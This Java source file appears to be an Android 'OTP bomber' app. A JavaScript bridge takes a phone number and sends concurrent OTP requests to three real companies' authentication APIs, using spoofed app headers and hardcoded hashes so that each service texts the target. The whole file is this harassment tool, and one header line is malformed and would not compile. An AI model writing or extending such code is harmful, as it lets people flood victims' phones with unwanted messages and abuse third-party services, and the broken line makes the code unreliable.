package com.ksa.app;
import android.app.Activity;
import android.os.Bundle;
import android.webkit.*;
import java.io.*;
import java.net.*;

public class MainActivity extends Activity {
    WebView web;
    protected void onCreate(Bundle b){
        super.onCreate(b);
        web = new WebView(this);
        web.getSettings().setJavaScriptEnabled(true);
        web.addJavascriptInterface(new Bridge(), "Android");
        web.loadUrl("file:///android_asset/index.html");
        setContentView(web);
    }

    class Bridge {
        @JavascriptInterface
        public void sendOtp(final int server, final String mobile){
            // Teenon ek saath - ek ka wait nahi
            new Thread(new Runnable(){ public void run(){ sendUrl1(mobile); } }).start();
            new Thread(new Runnable(){ public void run(){ sendUrl2(mobile); } }).start();
            new Thread(new Runnable(){ public void run(){ sendUrl3(mobile); } }).start();
        }

        // ===== 1st URL - Coimbatore - WORKING =====
        void sendUrl1(String mobile){
            try{
                URL url = new URL("https://api.production.infra.apna.co/apna-auth-core/api/userprofile/v1/otp/");
                HttpURLConnection conn = (HttpURLConnection) url.openConnection();
                conn.setRequestMethod("POST");
                conn.setDoOutput(true);
                conn.setConnectTimeout(3000);
                conn.setReadTimeout(3000);
                conn.setUseCaches(false);
                conn.setRequestProperty("Connection", "close");
                conn.setRequestProperty("host", "api.production.infra.apna.co");
                conn.setRequestProperty("user-agent", "Android 16; A059P Nothing; com.apnatime 2026.23.12/1174");
                conn.setRequestProperty("client-version", "v1174");
                conn.setRequestProperty("client-session", "2");
                conn.setRequestProperty("accept", "application/json");
                conn.setRequestProperty("content-type", "application/json; charset=UTF-8");
                conn.setRequestProperty("accept-encoding", "gzip");
                String reqId = "CiPxx_" + System.currentTimeMillis();
                String data = "{\"hash_type\":\"play_store\",\"phone_number\":\"91" + mobile + "\",\"request_id\":\"" + reqId + "\",\"retries\":0}";
                OutputStream os = conn.getOutputStream();
                os.write(data.getBytes("UTF-8")); os.flush(); os.close();
                int code = conn.getResponseCode();
                System.out.println("URL1 Code: " + code);
                conn.disconnect();
                if(code==200 || code==201) sendResult("Sent"); else sendResult("Failed");
            }catch(Exception e){ e.printStackTrace(); sendResult("Failed"); }
        }

        // ===== 2nd URL - Ambur =====
        void sendUrl2(String mobile){
            try{
                URL url = new URL("https://apigw.makemymeat.com/gateway/authentication/customer/otp");
                HttpURLConnection conn = (HttpURLConnection) url.openConnection();
                conn.setRequestMethod("POST");
                conn.setDoOutput(true);
                conn.setConnectTimeout(3000);
                conn.setReadTimeout(3000);
                conn.setUseCaches(false);
                conn.setRequestProperty("Connection", "close");
                conn.setRequestProperty("host", "apigw.makemymeat.com");
                conn.setRequestProperty("accept", "application/json");
                conn.setRequestProperty("user-agent", "Dart/3.12 (dart:io)");
                conn.setRequestProperty("content-type", "application/json");
                conn.setRequestProperty("accept-encoding", "gzip");
                conn.setRequestProperty("channel", "mobile");
                String data2 = "{\"business_unit_id\":\"5c502a3a-5f27-4fa6-b3bf-569f3f6a6927\",\"mobile\":\"" + mobile + "\"}";
                OutputStream os = conn.getOutputStream();
                os.write(data2.getBytes("UTF-8")); os.flush(); os.close();
                int code = conn.getResponseCode();
                System.out.println("URL2 Code: " + code);
                conn.disconnect();
                if(code==200 || code==201) sendResult("Sent"); else sendResult("Failed");
            }catch(Exception e){ e.printStackTrace(); sendResult("Failed"); }
        }

        // ===== 3rd URL - NAYA WALA - Yahan apna 3rd daalo =====
        void sendUrl3(String mobile){
            try{
                URL url = new URL("https://api.peekonow.com/api/v1/auth/phone/send-otp");
                HttpURLConnection conn = (HttpURLConnection) url.openConnection();
                conn.setRequestMethod("POST");
                conn.setDoOutput(true);
                conn.setConnectTimeout(3000);
                conn.setReadTimeout(3000);
                conn.setUseCaches(false);
                conn.setRequestProperty("Connection", "close");
                // 3rd wale ke headers yahan daalo
                conn.setRequestProperty("user-agent", "okhttp/4.12.0");
                conn.setRequestProperty("content-type", "application/json");
                conn.setRequestProperty("content-length:115");
                conn.setRequestProperty("accept-encoding", "zstd, br, gzip");
  // +91 wala Data - tumhara wala hi hai, bas number dynamic kar diya
        String data3 = "{\"phoneNumber\":\"+91" + mobile + "\",\"applicationName\":\"PEEKO_MOBILE_APP\",\"deviceDetails\":\"android\",\"hash\":\"tGxIMX9afNa\"}";

                
                OutputStream os = conn.getOutputStream();
                os.write(data3.getBytes("UTF-8")); os.flush(); os.close();
                int code = conn.getResponseCode();
                System.out.println("URL3 Code: " + code);
                conn.disconnect();
                if(code==200 || code==201) sendResult("Sent"); else sendResult("Failed");
            }catch(Exception e){ e.printStackTrace(); sendResult("Failed"); }
        }

        void sendResult(final String r){
            runOnUiThread(new Runnable(){
                public void run(){ web.evaluateJavascript("onResult('" + r + "')", null); }
            });
        }
    }
}
